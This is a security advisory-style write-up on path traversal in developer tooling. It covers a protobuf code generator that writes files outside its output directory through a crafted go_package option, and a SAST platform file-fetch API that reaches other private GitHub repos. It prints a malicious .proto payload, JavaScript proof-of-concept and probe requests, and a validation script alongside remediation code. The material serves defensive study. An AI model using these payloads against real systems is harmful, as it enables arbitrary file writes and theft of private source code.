# Path Traversal in Developer and Security Tooling

## Overview

Developer tooling — build tools, code generators, schema processors, SAST/DAST — = high-value traversal target:

- Run on dev machines or CI/CD with elevated FS access
- Integrate with SCM via broad OAuth tokens spanning multiple repos
- Parse attacker-controlled input, derive output paths from embedded metadata
- Trusted implicitly, rarely subject to same scrutiny as user-facing apps

Two variants: arbitrary file write during schema processing (supply-chain), and cross-repo private code access through SAST file-fetch API.

**Severity:** P2 both.

---

## Indicators of Vulnerability

- Build tool / code generator writes output, derives path from input metadata (`go_package`, `java_package`, namespace)
- SAST/DAST platform with endpoint fetching file contents from linked repo, accepting `path`, `file`, `filename`
- Platform's SCM integration uses single OAuth/PAT with access to multiple repos
- `path` resolves against URL template `https://raw.githubusercontent.com/{user}/{repo}/{branch}/{file}` without validating `{file}` stays in repo

---

## Variant 1: Schema/Code Generator Output Path Traversal

Code generator (protodump) derives output path from `go_package` option in protobuf descriptor. Constructed with `path.Join()`, never validated → malicious `go_package` escapes output dir.

```go
func (pd *ProtoDefinition) Filename() string {
    goPackage := pd.pb.GetOptions().GetGoPackage()
    index := strings.Index(goPackage, ";")
    if index == -1 {
        return pd.descriptor.Path()
    }
    // BUG: goPackage[:index] is attacker-controlled, never sanitized
    return path.Join(goPackage[:index], path.Base(pd.descriptor.Path()))
}
```

```go
filename := definition.Filename()
if strings.HasSuffix(filename, ".proto") {
    dir := path.Join(*output, path.Dir(filename))
    final := path.Join(dir, path.Base(filename))
    os.MkdirAll(dir, 0700)
    os.WriteFile(final, []byte(definition.String()), 0700)  // writes to attacker-controlled path
}
```

**Malicious .proto payload:**
```protobuf
syntax = "proto3";
package exploit;

option go_package = "../../../tmp/pwned;exploit";  // traversal in path component

message MaliciousMessage {
    string data = 1;
}
```

Run tool with `-output ./safe_output` → file written to `/tmp/pwned/evil.proto`.

**Generalized testing pattern:**

| Tool Category | Metadata Field | Risk |
|---|---|---|
| Protobuf code generators | `go_package`, `java_package`, `csharp_namespace` | Output path |
| Thrift compilers | `namespace` directive | Output dir |
| OpenAPI generators | `x-filepath`, tag names, server URL | Output path |
| GraphQL codegen | schema directives, type names | Output path |

**Remediation:**
```go
absOutput, _ := filepath.Abs(outputDir)
absFinal, _ := filepath.Abs(finalPath)
if !strings.HasPrefix(absFinal, absOutput+string(filepath.Separator)) {
    log.Fatalf("path traversal detected: %s escapes %s", absFinal, absOutput)
}
```

---

## Variant 2: SAST Platform File-Fetch API Cross-Repository Traversal

SAST platform (Snyk Code) displays code snippets fetching from linked GitHub. File-fetch endpoint accepts `path` not validated for traversal. Platform uses victim org's GitHub OAuth → access to all authorized repos, not just imported ones → traversal in `path` reaches any private repo accessible by token.

```
POST /org/[ORG_ID]/project/[PROJECT_ID]/sast-issues/[ISSUE_ID]/file
{"path": "../../secret/main/secret.txt"}
```

`path` incorporated into GitHub raw URL without sanitization:
```
# Intended: https://raw.githubusercontent.com/{user}/{imported-repo}/{branch}/{path}
# With traversal "../../secret-repo/main/secret.txt":
# → https://raw.githubusercontent.com/{user}/secret-repo/main/secret.txt
```

**PoC:**
```javascript
let res = await fetch("<sast-platform-host>/org/[ORG_ID]/project/[PROJECT_ID]/sast-issues/[ISSUE_ID]/file", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ path: "../../secret-repo/main/secret.txt" })
});
// 200 OK — content from private secret-repo
```

**Depth probe:**
```javascript
let depthCheck = await fetch("<endpoint>", {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ path: "../../../../" })
});
// 200 with HTML = confirms raw.githubusercontent.com URL construction
```

---

## Validation

**V1:**
```bash
echo "original" > /tmp/pwned/canary.proto
./protodump -binary malicious_binary -output ./safe_output
cat /tmp/pwned/canary.proto  # if content matches extracted .proto, traversal succeeded
```

---

## Key Takeaways

- **Developer tooling = under-audited surface.** Build tools, code generators, SAST trusted implicitly, handle attacker input → influence FS + network ops.
- **Input metadata influencing output paths must be sanitized.** Any tool deriving output path from `go_package`, namespace, etc. must validate via absolute path comparison.
- **SAST/code analysis platforms hold privileged SCM tokens.** OAuth granted to SAST has read access to all user repos. Path traversal in file-fetch = blast radius across every private repo in org.
- **"Only imported repositories accessible" assumption breaks under traversal.** Project-level access controls don't protect against traversal if backend SCM token has broader scope.
- **Discovery vector:** Observe API calls in browser DevTools. Any endpoint accepting `path`/`file`/`filename` fetching from storage backend = traversal candidate.
